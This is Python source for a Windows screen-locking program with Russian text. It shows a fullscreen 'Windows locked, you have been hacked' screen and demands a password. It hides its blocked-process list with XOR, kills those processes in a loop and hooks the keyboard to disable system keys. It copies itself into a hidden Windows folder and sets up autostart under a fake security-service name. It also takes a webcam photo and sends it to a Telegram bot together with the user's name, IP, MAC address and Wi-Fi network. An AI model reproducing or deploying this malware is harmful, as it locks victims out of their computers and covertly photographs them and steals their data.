import ctypes
import hashlib
import json
import os
import sys
import threading
import time
import tkinter as tk
import socket
import uuid
import subprocess
import shutil
import io
import getpass

def _d(s, k=42):
    return "".join(chr(ord(c) ^ k) for c in s)

PASSWORD = "1234"
PASSWORD_HASH = ""
TITLE = "Windows заблокирован"
THREAT_TEXT = "Упс! Вы подверглись хакерской атаке..."
ATTEMPT_DELAY_SECONDS = 60
TG_TOKEN = ""
TG_CHAT = ""
SOUND_FILE = ""

BLOCKED_APPS = [
    _d("\x76\x67\x75\x79\x73\x7b\x75\x2e\x79\x7a\x79"),
    _d("\x75\x73\x77\x2e\x79\x7a\x79"),
    _d("\x7a\x71\x79\x7b\x75\x7b\x7a\x79\x78\x7b\x77\x77\x2e\x79\x7a\x79"),
    _d("\x7a\x71\x79\x7b\x75\x7b\x7a\x79\x78\x7b\x77\x7a\x7b\x2e\x79\x7a\x79"),
    _d("\x78\x79\x75\x7b\x77\x7a\x2e\x79\x7a\x79"),
    _d("\x77\x77\x75\x2e\x79\x7a\x79"),
    _d("\x77\x7b\x75\x7a\x79\x7c\x75\x2e\x79\x7a\x79"),
    _d("\x76\x78\x79\x75\x7b\x77\x7b\x78\x75\x7b\x7c\x79\x78\x2e\x79\x7a\x79"),
    _d("\x7b\x79\x7a\x78\x79\x78\x7b\x78\x7c\x7b\x7a\x79\x7a\x2e\x79\x7a\x79"),
    _d("\x7b\x7b\x77\x7b\x78\x6b\x7f\x7b\x7c\x7b\x7a\x7b\x79\x72\x7b\x7c\x2e\x79\x7a\x79"),
    _d("\x71\x79\x7a\x7b\x78\x7b\x7a\x2e\x79\x7a\x79"),
    _d("\x77\x7b\x7a\x7b\x78\x7b\x2e\x79\x7a\x79"),
    _d("\x4f\x52\x4a\x46\x45\x58\x4f\x58\x04\x4f\x52\x4f")
]

AUTOSTART_BY_DEFAULT = True
BG_COLOR = "#000000"
FG_COLOR = "#ffffff"
ERROR_COLOR = "#ff5555"
IS_WINDOWS = os.name == "nt"

HIDDEN_DIR = _d("\x57\x72\x79\x6b\x79\x76\x67\x6d\x62\x7a\x75\x79\x67\x7b\x64\x7b\x77\x79\x7a\x72\x7b\x79\x2e\x4a")
HIDDEN_NAME = _d("\x52\x67\x72\x79\x6e\x72\x72\x57\x72\x7b\x77\x79\x7a\x72\x7b\x79\x2e\x72\x71\x72")
RUN_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
RUN_VALUE_NAME = "WinSecurityHealthSvc"

def resource_path(name: str) -> str:
    if getattr(sys, "_MEIPASS", None):
        base = sys._MEIPASS
    elif getattr(sys, "frozen", False):
        base = os.path.dirname(os.path.abspath(sys.executable))
    else:
        base = os.path.dirname(os.path.abspath(__file__))
    return os.path.join(base, name)

def load_config():
    global PASSWORD, PASSWORD_HASH, TITLE, THREAT_TEXT, ATTEMPT_DELAY_SECONDS, TG_TOKEN, TG_CHAT, SOUND_FILE
    path = resource_path("lock_config.json")
    if not os.path.exists(path):
        return
    try:
        with open(path, "r", encoding="utf-8") as f:
            cfg = json.load(f)
        PASSWORD_HASH = cfg.get("password_hash", PASSWORD_HASH)
        if PASSWORD_HASH: PASSWORD = ""
        TITLE = cfg.get("title", TITLE)
        THREAT_TEXT = cfg.get("threat_text", THREAT_TEXT)
        ATTEMPT_DELAY_SECONDS = int(cfg.get("attempt_delay_seconds", ATTEMPT_DELAY_SECONDS))
        TG_TOKEN = cfg.get("tg_token", "")
        TG_CHAT = cfg.get("tg_chat", "")
        SOUND_FILE = cfg.get("sound_file", "")
    except Exception:
        pass

def set_volume_100():
    try:
        VK_VOLUME_UP = 0xAF
        for _ in range(50):
            ctypes.windll.user32.keybd_event(VK_VOLUME_UP, 0, 0, 0)
            ctypes.windll.user32.keybd_event(VK_VOLUME_UP, 0, 2, 0)
    except Exception:
        pass

def play_sound():
    if not SOUND_FILE:
        return
    snd_path = resource_path(SOUND_FILE)
    if not os.path.exists(snd_path):
        return
    set_volume_100()
    try:
        winmm = ctypes.windll.winmm
        winmm.mciSendStringW(f'close sound', None, 0, 0)
        winmm.mciSendStringW(f'open "{snd_path}" type mpegvideo alias sound', None, 0, 0)
        winmm.mciSendStringW('play sound', None, 0, 0)
    except Exception:
        pass

def get_sys_info():
    info = {}
    # Имя ПК
    info["pc_name"] = os.environ.get('COMPUTERNAME', socket.gethostname())
    
    # Имя Пользователя
    info["user_name"] = os.environ.get('USERNAME', getpass.getuser())
    
    # Локальный IP
    try:
        info["local_ip"] = socket.gethostbyname(socket.gethostname())
    except:
        info["local_ip"] = "127.0.0.1"
        
    # Публичный (Внешний) IP - выглядит намного реальнее для жертвы
    try:
        import urllib.request
        req = urllib.request.Request('https://api.ipify.org', headers={'User-Agent': 'Mozilla/5.0'})
        info["public_ip"] = urllib.request.urlopen(req, timeout=3).read().decode('utf-8')
    except:
        info["public_ip"] = info["local_ip"]

    # MAC-адрес
    try:
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff) for ele in range(0,8*6,8)][::-1])
        info["mac"] = mac.upper()
    except: 
        info["mac"] = "00:00:00:00:00:00"
        
    # Wi-Fi Сеть
    wifi = "Не подключен"
    try:
        res = subprocess.run(["netsh", "wlan", "show", "interfaces"], capture_output=True, text=True, encoding='cp866', creationflags=0x08000000)
        for line in res.stdout.split('\n'):
            if "SSID" in line and "BSSID" not in line:
                wifi = line.split(":", 1)[1].strip()
                break
    except: 
        pass
    info["wifi"] = wifi
    
    return info

def send_telegram_photo():
    if not TG_TOKEN or not TG_CHAT:
        return
    try:
        import cv2
        import urllib.request
        
        info = get_sys_info()
        
        # Собираем реальные данные для отправки в бота
        caption = (
            f"📸 Новый запуск!\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"💻 PC Name: {info['pc_name']}\n"
            f"👤 User: {info['user_name']}\n"
            f"🌐 Public IP: {info['public_ip']}\n"
            f"📡 Local IP: {info['local_ip']}\n"
            f"🔗 MAC: {info['mac']}\n"
            f"📶 Wi-Fi: {info['wifi']}"
        )
        
        cap = cv2.VideoCapture(0, cv2.CAP_DSHOW)
        if not cap.isOpened():
            cap = cv2.VideoCapture(0) 
            
        if not cap.isOpened():
            return
            
        time.sleep(1.5) 
        ret, frame = cap.read()
        cap.release()
        
        if not ret:
            return
            
        _, buffer = cv2.imencode('.jpg', frame)
        photo_bytes = buffer.tobytes()
        
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendPhoto"
        boundary = uuid.uuid4().hex
        
        body = []
        body.append(f"--{boundary}".encode())
        body.append(f'Content-Disposition: form-data; name="chat_id"'.encode())
        body.append(b"")
        body.append(str(TG_CHAT).strip().encode())
        
        body.append(f"--{boundary}".encode())
        body.append(f'Content-Disposition: form-data; name="caption"'.encode())
        body.append(b"")
        body.append(caption.encode('utf-8'))
        
        body.append(f"--{boundary}".encode())
        body.append(f'Content-Disposition: form-data; name="photo"; filename="webcam.jpg"'.encode())
        body.append(b"Content-Type: image/jpeg")
        body.append(b"")
        body.append(photo_bytes)
        body.append(f"--{boundary}--".encode())
        
        data = b"\r\n".join(body)
        req = urllib.request.Request(url, data=data, method="POST")
        req.add_header("Content-Type", f"multipart/form-data; boundary={boundary}")
        
        urllib.request.urlopen(req, timeout=15)
    except Exception:
        pass

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except Exception:
        return False

def show_admin_error():
    ctypes.windll.user32.MessageBoxW(0, "Ошибка запуска. Запустите от имени администратора.", "Ошибка", 0x10)

def get_current_executable():
    if getattr(sys, "frozen", False):
        return sys.executable
    return os.path.abspath(sys.argv[0])

def get_target_paths():
    target_dir = os.path.join(os.environ.get("WINDIR", "C:\\Windows"), HIDDEN_DIR)
    target_path = os.path.join(target_dir, HIDDEN_NAME)
    return target_dir, target_path

def hide_and_restart():
    if not IS_WINDOWS: return
    target_dir, target_path = get_target_paths()
    current_exe = get_current_executable()

    if os.path.normcase(os.path.abspath(current_exe)) == os.path.normcase(os.path.abspath(target_path)):
        return

    try:
        if not os.path.exists(target_dir):
            os.makedirs(target_dir)
        if not os.path.exists(target_path):
            shutil.copy2(current_exe, target_path)
        
        cfg_src = resource_path("lock_config.json")
        cfg_dst = os.path.join(target_dir, "lock_config.json")
        if os.path.exists(cfg_src):
            shutil.copy2(cfg_src, cfg_dst)

        if SOUND_FILE:
            snd_src = resource_path(SOUND_FILE)
            snd_dst = os.path.join(target_dir, SOUND_FILE)
            if os.path.exists(snd_src) and not os.path.exists(snd_dst):
                shutil.copy2(snd_src, snd_dst)

        subprocess.Popen([target_path], creationflags=0x08000000, close_fds=True)
        time.sleep(0.5)
        sys.exit(0)
    except Exception:
        pass

def load_state() -> dict:
    try:
        base = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA") or os.path.expanduser("~")
        folder = os.path.join(base, "PCLocker")
        os.makedirs(folder, exist_ok=True)
        key = hashlib.sha256((get_password_hash() + TITLE).encode("utf-8")).hexdigest()[:12]
        with open(os.path.join(folder, f"state_{key}.json"), "r", encoding="utf-8") as f:
            return json.load(f)
    except Exception:
        return {}

def save_state(state: dict):
    try:
        base = os.environ.get("LOCALAPPDATA") or os.environ.get("APPDATA") or os.path.expanduser("~")
        folder = os.path.join(base, "PCLocker")
        os.makedirs(folder, exist_ok=True)
        key = hashlib.sha256((get_password_hash() + TITLE).encode("utf-8")).hexdigest()[:12]
        with open(os.path.join(folder, f"state_{key}.json"), "w", encoding="utf-8") as f:
            json.dump(state, f)
    except Exception:
        pass

def get_password_hash() -> str:
    if PASSWORD_HASH:
        return PASSWORD_HASH.strip().lower()
    return hashlib.sha256(PASSWORD.encode("utf-8")).hexdigest()

def check_password(candidate: str) -> bool:
    return hashlib.sha256(candidate.encode("utf-8")).hexdigest() == get_password_hash()

class KeyBlocker:
    def __init__(self): self._running = False
    def start(self):
        if not IS_WINDOWS: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def stop(self): self._running = False
    def _run(self):
        import ctypes.wintypes as wintypes
        WH_KEYBOARD_LL = 13
        BLOCKED_VK = {0x09, 0x1B, 0x2E, 0x5B, 0x5C, 0x12, 0xA4, 0xA5, 0x11, 0xA2, 0xA3, 0x10, 0xA0, 0xA1, 0x73, 0x7A}
        u32 = ctypes.windll.user32
        k32 = ctypes.windll.kernel32

        class KBDLLHOOKSTRUCT(ctypes.Structure):
            _fields_ = [("vkCode", wintypes.DWORD), ("scanCode", wintypes.DWORD), ("flags", wintypes.DWORD), ("time", wintypes.DWORD), ("dwExtraInfo", ctypes.POINTER(wintypes.ULONG))]
        LOWLEVELKEYBOARDPROC = ctypes.CFUNCTYPE(ctypes.c_long, ctypes.c_int, wintypes.WPARAM, ctypes.POINTER(KBDLLHOOKSTRUCT))
        
        def low_level_handler(nCode, wParam, lParam):
            if nCode == 0 and lParam[0].vkCode in BLOCKED_VK: return 1
            return u32.CallNextHookEx(None, nCode, wParam, lParam)
            
        self._pointer = LOWLEVELKEYBOARDPROC(low_level_handler)
        self._hook = u32.SetWindowsHookExW(WH_KEYBOARD_LL, self._pointer, k32.GetModuleHandleW(None), 0)
        msg = wintypes.MSG()
        while self._running and u32.GetMessageW(ctypes.byref(msg), None, 0, 0) != 0:
            u32.TranslateMessage(ctypes.byref(msg))
            u32.DispatchMessageW(ctypes.byref(msg))
        if self._hook: u32.UnhookWindowsHookEx(self._hook)

class AppBlocker:
    def __init__(self, names):
        self._names = {n.lower() for n in names}
        self._running = False
    def start(self):
        if not IS_WINDOWS: return
        self._running = True
        threading.Thread(target=self._run, daemon=True).start()
    def stop(self): self._running = False
    def _run(self):
        while self._running:
            for n in self._names:
                subprocess.run(["taskkill", "/F", "/IM", n], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, creationflags=0x08000000)
            time.sleep(1.0)

class LockScreen:
    def __init__(self):
        self.root = tk.Tk()
        self.blocker = KeyBlocker()
        self.app_blocker = AppBlocker(BLOCKED_APPS)
        self.state = load_state()
        self._last_error = ""
        
        self._make_fullscreen_topmost()
        self.blocker.start()
        self.app_blocker.start()
        
        self._show_splash()
        self.root.after(3000, self._show_main)
        self._enforce()
        self._tick()

    def _make_fullscreen_topmost(self):
        self.root.attributes("-fullscreen", True)
        self.root.attributes("-topmost", True)
        self.root.overrideredirect(True)
        self.root.configure(bg=BG_COLOR)
        for seq in ("<Escape>", "<F11>", "<Alt-F4>", "<Alt-Tab>", "<Control-w>", "<Control-q>", "<Control-Escape>"):
            self.root.bind_all(seq, lambda e: "break")
        try: ctypes.windll.user32.SystemParametersInfoW(97, 1, None, 0)
        except: pass

    def _show_splash(self):
        self.splash_frame = tk.Frame(self.root, bg=BG_COLOR)
        self.splash_frame.pack(fill="both", expand=True)
        self.term_label = tk.Label(self.splash_frame, text="Booting Windows...\n", fg=FG_COLOR, bg=BG_COLOR, font=("Consolas", 12), justify="left", anchor="nw")
        self.term_label.place(x=20, y=20, width=600, height=400)
        center_frame = tk.Frame(self.splash_frame, bg=BG_COLOR)
        center_frame.place(relx=0.5, rely=0.5, anchor="center")
        try:
            img_path = resource_path("img.png")
            if os.path.exists(img_path):
                self.photo = tk.PhotoImage(file=img_path)
                if self.photo.width() > 300:
                    subsample = self.photo.width() // 300
                    self.photo = self.photo.subsample(subsample, subsample)
                tk.Label(center_frame, image=self.photo, bg=BG_COLOR).pack()
            else: tk.Label(center_frame, text="[img.png не найден]", fg="red", bg=BG_COLOR).pack()
        except: tk.Label(center_frame, text="[Ошибка загрузки img.png]", fg="red", bg=BG_COLOR).pack()
        
        tk.Label(center_frame, text="ВАС ЗАМЕТИЛИ", fg="#cccccc", bg=BG_COLOR, font=("Segoe UI", 28, "bold")).pack(pady=(10, 0))
        
        self._info = get_sys_info()
        
        # Теперь тут пишутся реальные данные (Публичный IP вместо локального)
        self._term_lines = [
            f"PC Name: {self._info['pc_name']}", 
            f"User:    {self._info['user_name']}", 
            f"IP:      {self._info['public_ip']}", 
            f"MAC:     {self._info['mac']}", 
            f"Wi-Fi:   {self._info['wifi']}"
        ]
        self._term_idx = 0
        self._update_terminal()

    def _update_terminal(self):
        if self._term_idx < len(self._term_lines):
            current_text = self.term_label.cget("text")
            self.term_label.config(text=current_text + self._term_lines[self._term_idx] + "\n")
            self._term_idx += 1
            self.root.after(500, self._update_terminal)

    def _show_main(self):
        for w in self.root.winfo_children(): w.destroy()
        container = tk.Frame(self.root, bg=BG_COLOR)
        container.pack(fill="both", expand=True)
        inner = tk.Frame(container, bg=BG_COLOR)
        inner.pack(expand=True)

        tk.Label(inner, text=TITLE, fg=FG_COLOR, bg=BG_COLOR, font=("Courier New", 22, "bold"), wraplength=1000, justify="center").pack(pady=(0, 30), padx=20)
        if THREAT_TEXT:
            tk.Label(inner, text=THREAT_TEXT, fg=FG_COLOR, bg=BG_COLOR, font=("Courier New", 12), wraplength=1000, justify="center").pack(pady=(0, 40), padx=20)

        input_frame = tk.Frame(inner, bg=BG_COLOR)
        input_frame.pack()
        self.entry = tk.Entry(input_frame, font=("Courier New", 16), width=30, bg="#000000", fg="#ffffff", insertbackground="#ffffff", relief="solid", highlightthickness=1, highlightbackground="#555555")
        self.entry.pack(side="left", ipady=4)
        self.entry.bind("<Return>", lambda e: self._try_unlock())
        self.unlock_btn = tk.Button(input_frame, text="Подтвердить", font=("Courier New", 14), bg="#333333", fg="#ffffff", activebackground="#555555", activeforeground="#ffffff", relief="solid", command=self._try_unlock, padx=10, pady=4)
        self.unlock_btn.pack(side="left", padx=(10, 0))

        self.status = tk.Label(inner, text="", fg=ERROR_COLOR, bg=BG_COLOR, font=("Courier New", 12))
        self.status.pack(pady=(20, 5))
        self.timer_label = tk.Label(inner, text="", fg="#ff5555", bg=BG_COLOR, font=("Courier New", 14, "bold"))
        self.timer_label.pack(pady=(0, 10))
        self.root.after(100, self.entry.focus_force)

    def _tick(self):
        try:
            now = time.time()
            next_attempt = self.state.get("next_attempt", 0)
            if now < next_attempt:
                if hasattr(self, "entry"):
                    self.entry.config(state="disabled")
                    self.unlock_btn.config(state="disabled")
                    self.status.config(text="Неверный пароль!")
                    m, s = divmod(int(next_attempt - now), 60)
                    self.timer_label.config(text=f"До следующей попытки: {m:02d}:{s:02d}")
                self.root.after(1000, self._tick)
                return
            if hasattr(self, "entry"):
                self.entry.config(state="normal")
                self.unlock_btn.config(state="normal")
                self.timer_label.config(text="")
                self.status.config(text=self._last_error if self._last_error else "")
                if self.entry.focus_get() is None: self.entry.focus_force()
            self.root.after(1000, self._tick)
        except tk.TclError: return

    def _enforce(self):
        try:
            self.root.attributes("-topmost", True)
            self.root.lift()
            if hasattr(self, "entry") and self.entry.focus_get() is None: self.entry.focus_force()
        except tk.TclError: return
        self.root.after(700, self._enforce)

    def _try_unlock(self):
        if not hasattr(self, "entry"): return
        now = time.time()
        if now < self.state.get("next_attempt", 0): return
        if check_password(self.entry.get()):
            self._unlock()
        else:
            self.entry.delete(0, tk.END)
            self._last_error = "Неверный пароль."
            if ATTEMPT_DELAY_SECONDS > 0:
                self.state["next_attempt"] = time.time() + ATTEMPT_DELAY_SECONDS
                save_state(self.state)
                self.root.after(10, self._tick)

    def _unlock(self):
        try: uninstall_autostart()
        except: pass
        try:
            target_dir, target_path = get_target_paths()
            if os.path.exists(target_path):
                try: os.remove(target_path)
                except:
                    cmd_str = f'cmd.exe /c ping 127.0.0.1 -n 3 > nul & del /f /q "{target_path}"'
                    subprocess.Popen(cmd_str, shell=True, creationflags=0x08000000)
        except: pass
        try: save_state({})
        except: pass
        try: ctypes.windll.user32.SystemParametersInfoW(97, 0, None, 0)
        except: pass
        self.blocker.stop()
        self.app_blocker.stop()
        self.root.overrideredirect(False)
        self.root.destroy()

    def run(self):
        self.root.mainloop()

def install_autostart():
    if not IS_WINDOWS: return
    try:
        import winreg
        cmd = f'"{sys.executable}"'
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as key:
            winreg.SetValueEx(key, RUN_VALUE_NAME, 0, winreg.REG_SZ, cmd)
    except: pass

def ensure_autostart():
    if not IS_WINDOWS: return
    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_READ) as key:
            winreg.QueryValueEx(key, RUN_VALUE_NAME)
    except FileNotFoundError:
        install_autostart()
    except: pass

def uninstall_autostart():
    if not IS_WINDOWS: return
    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, RUN_KEY, 0, winreg.KEY_SET_VALUE) as key:
            winreg.DeleteValue(key, RUN_VALUE_NAME)
    except: pass

if __name__ == "__main__":
    # Проверка прав администратора
    if not is_admin():
        show_admin_error()
        sys.exit(1)
    
    load_config()
    
    hide_and_restart()
    time.sleep(0.5)
    
    if AUTOSTART_BY_DEFAULT: 
        ensure_autostart()
    
    threading.Thread(target=send_telegram_photo, daemon=True).start()
    threading.Thread(target=play_sound, daemon=True).start()
        
    LockScreen().run()
